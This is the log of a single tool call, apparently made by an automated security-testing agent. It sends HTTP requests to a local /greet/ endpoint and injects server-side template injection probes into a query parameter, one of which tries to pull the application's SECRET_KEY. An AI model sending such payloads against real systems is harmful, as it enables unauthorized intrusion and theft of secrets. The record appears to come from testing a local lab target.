# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"concurrent":1,"fuzztag":true,"max-requests":4,"packet":"GET /greet/?name={{params(p)}} HTTP/1.1\r\nHost: localhost:32774\r\nUser-Agent: Mozilla/5.0\r\n\r\n","variables":{"p":["hello","{{7*7}}","${7*7}","{{settings.SECRET_KEY}}"]}},"identifier":"ssti_probe_greet"}
```

